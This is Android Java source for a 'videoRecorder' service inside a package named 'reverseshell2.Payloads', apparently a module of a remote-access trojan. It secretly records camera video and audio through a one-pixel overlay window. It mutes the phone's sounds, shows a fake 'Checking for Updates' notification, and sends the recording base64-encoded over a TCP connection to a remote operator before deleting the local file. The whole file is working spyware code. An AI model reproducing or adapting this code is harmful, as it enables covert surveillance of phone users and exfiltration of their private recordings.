package com.example.reverseshell2.Payloads;

import android.app.Notification;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.graphics.PixelFormat;
import android.hardware.Camera;
import android.media.AudioManager;
import android.media.CamcorderProfile;
import android.media.MediaRecorder;
import android.os.Build;
import android.os.IBinder;
import android.util.Base64;
import android.util.Log;
import android.view.Gravity;
import android.view.SurfaceHolder;
import android.view.SurfaceView;
import android.view.WindowManager;

import androidx.annotation.Nullable;
import androidx.core.app.NotificationCompat;

import com.example.reverseshell2.R;
import com.example.reverseshell2.functions;
import com.example.reverseshell2.tcpConnection;

import java.io.BufferedInputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.IOException;
import java.io.OutputStream;

public class videoRecorder extends Service {

    private WindowManager windowManager;
    private SurfaceView surfaceView;
    private Camera camera = null;
    private MediaRecorder mediaRecorder = null;
    static String TAG = "videoRecoderClass";
    private boolean viewAdded = false;

    File videoFile;

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (intent == null) {
            return START_STICKY;
        }
        String ins = intent.getStringExtra("ins");
        if ("startFore".equals(ins)) {
            new functions(getApplicationContext()).createNotiChannel(getApplicationContext());
            Notification notification = new NotificationCompat.Builder(getApplicationContext(), "channelid")
                    .setContentTitle("Checking for Updates")
                    .setContentText("Fetching")
                    .setSmallIcon(R.mipmap.ic_launcher)
                    .setProgress(0, 0, true)
                    .build();
            startForeground(1234, notification);
            String id = intent.getStringExtra("cameraid");
            startVideo(Integer.parseInt(id), tcpConnection.out);
        } else if ("stopFore".equals(ins)) {
            videoStop(tcpConnection.out);
        }
        return START_STICKY;
    }

    @SuppressWarnings("deprecation")
    public void startVideo(final int cameraID, final OutputStream outputStream) {
        if (outputStream == null) {
            stopSelf();
            return;
        }
        File outputDir = getApplicationContext().getCacheDir();
        try {
            videoFile = File.createTempFile("sound", ".mp4", outputDir);
        } catch (IOException e) {
            e.printStackTrace();
            stopSelf();
            return;
        }

        windowManager = (WindowManager) getSystemService(Context.WINDOW_SERVICE);
        surfaceView = new SurfaceView(getApplicationContext());
        int windowType = Build.VERSION.SDK_INT >= Build.VERSION_CODES.O
                ? WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY
                : WindowManager.LayoutParams.TYPE_TOAST;
        final WindowManager.LayoutParams layoutParams = new WindowManager.LayoutParams(
                1, 1,
                windowType,
                WindowManager.LayoutParams.FLAG_WATCH_OUTSIDE_TOUCH,
                PixelFormat.TRANSLUCENT
        );
        layoutParams.gravity = Gravity.LEFT | Gravity.TOP;

        try {
            windowManager.addView(surfaceView, layoutParams);
            viewAdded = true;
        } catch (Exception e) {
            e.printStackTrace();
            writeAsync(outputStream, "Overlay permission not granted\n");
            stopSelf();
            return;
        }

        surfaceView.getHolder().addCallback(new SurfaceHolder.Callback() {
            @Override
            public void surfaceCreated(SurfaceHolder surfaceHolder) {
                muteAudio();
                try {
                    camera = Camera.open(cameraID);
                } catch (Exception e) {
                    Log.d(TAG, "Error in opening camera");
                    e.printStackTrace();
                    writeAsync(outputStream, "Failed to open camera\n");
                    return;
                }
                if (camera == null) {
                    writeAsync(outputStream, "Failed to open camera\n");
                    return;
                }

                try {
                    mediaRecorder = new MediaRecorder();
                    camera.unlock();
                    mediaRecorder.setPreviewDisplay(surfaceHolder.getSurface());
                    mediaRecorder.setCamera(camera);
                    mediaRecorder.setAudioSource(MediaRecorder.AudioSource.CAMCORDER);
                    mediaRecorder.setVideoSource(MediaRecorder.VideoSource.CAMERA);
                    mediaRecorder.setProfile(CamcorderProfile.get(cameraID, CamcorderProfile.QUALITY_480P));
                    mediaRecorder.setOutputFile(videoFile.getAbsolutePath());
                    mediaRecorder.prepare();
                    mediaRecorder.start();
                    writeAsync(outputStream, "Started Recording Video\n");
                } catch (Exception e) {
                    e.printStackTrace();
                    writeAsync(outputStream, "Error in Initializing Camera: " + e.getMessage() + "\n");
                    releaseRecorder();
                }
            }

            @Override
            public void surfaceChanged(SurfaceHolder surfaceHolder, int i, int i1, int i2) {
            }

            @Override
            public void surfaceDestroyed(SurfaceHolder surfaceHolder) {
            }
        });
    }

    @SuppressWarnings("deprecation")
    private void muteAudio() {
        try {
            AudioManager audioManager = (AudioManager) getApplicationContext().getSystemService(Context.AUDIO_SERVICE);
            if (audioManager == null) {
                return;
            }
            audioManager.setStreamMute(AudioManager.STREAM_SYSTEM, true);
            audioManager.setStreamMute(AudioManager.STREAM_MUSIC, true);
            audioManager.setStreamVolume(AudioManager.STREAM_ALARM, 0, 0);
            audioManager.setStreamVolume(AudioManager.STREAM_DTMF, 0, 0);
            audioManager.setStreamVolume(AudioManager.STREAM_NOTIFICATION, 0, 0);
            audioManager.setStreamVolume(AudioManager.STREAM_RING, 0, 0);
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    public void videoStop(final OutputStream outputStream) {
        if (outputStream == null) {
            cleanup();
            stopSelf();
            return;
        }
        if (mediaRecorder == null) {
            writeAsync(outputStream, "Video Service Not Started\n");
            cleanup();
            stopSelf();
            return;
        }
        try {
            mediaRecorder.stop();
        } catch (RuntimeException e) {
            writeAsync(outputStream, "Video Service Not Started\n");
            releaseRecorder();
            cleanup();
            if (videoFile != null) {
                videoFile.delete();
            }
            stopSelf();
            return;
        }
        releaseRecorder();
        cleanup();

        if (videoFile != null && videoFile.exists() && videoFile.length() != 0) {
            sendData(videoFile, outputStream);
        } else {
            writeAsync(outputStream, "Error in getting Video\n");
            stopSelf();
        }
        if (videoFile != null) {
            videoFile.delete();
        }
    }

    @SuppressWarnings("deprecation")
    private void releaseRecorder() {
        if (mediaRecorder != null) {
            try {
                mediaRecorder.reset();
                mediaRecorder.release();
            } catch (Exception ignored) {
            }
            mediaRecorder = null;
        }
        if (camera != null) {
            try {
                camera.lock();
            } catch (Exception ignored) {
            }
            try {
                camera.release();
            } catch (Exception ignored) {
            }
            camera = null;
        }
    }

    private void cleanup() {
        if (viewAdded && windowManager != null && surfaceView != null) {
            try {
                windowManager.removeView(surfaceView);
            } catch (Exception ignored) {
            }
            viewAdded = false;
        }
    }

    private void writeAsync(final OutputStream outputStream, final String message) {
        new Thread(() -> {
            try {
                outputStream.write(message.getBytes("UTF-8"));
            } catch (IOException e) {
                e.printStackTrace();
            }
        }).start();
    }

    public void sendData(File file, final OutputStream outputStream) {
        writeAsync(outputStream, "stopVideo123\n");
        byte[] data = new byte[(int) file.length()];
        try (BufferedInputStream buf = new BufferedInputStream(new FileInputStream(file))) {
            int read = 0;
            while (read < data.length) {
                int n = buf.read(data, read, data.length - read);
                if (n < 0) {
                    break;
                }
                read += n;
            }
            final String encodedVideo = Base64.encodeToString(data, Base64.DEFAULT);
            new Thread(() -> {
                try {
                    outputStream.write(encodedVideo.getBytes("UTF-8"));
                    outputStream.write("END123\n".getBytes("UTF-8"));
                } catch (IOException e) {
                    e.printStackTrace();
                }
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.N) {
                    stopForeground(STOP_FOREGROUND_REMOVE);
                } else {
                    stopForeground(true);
                }
                stopSelf();
            }).start();
        } catch (Exception e) {
            e.printStackTrace();
            stopSelf();
        }
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }
}
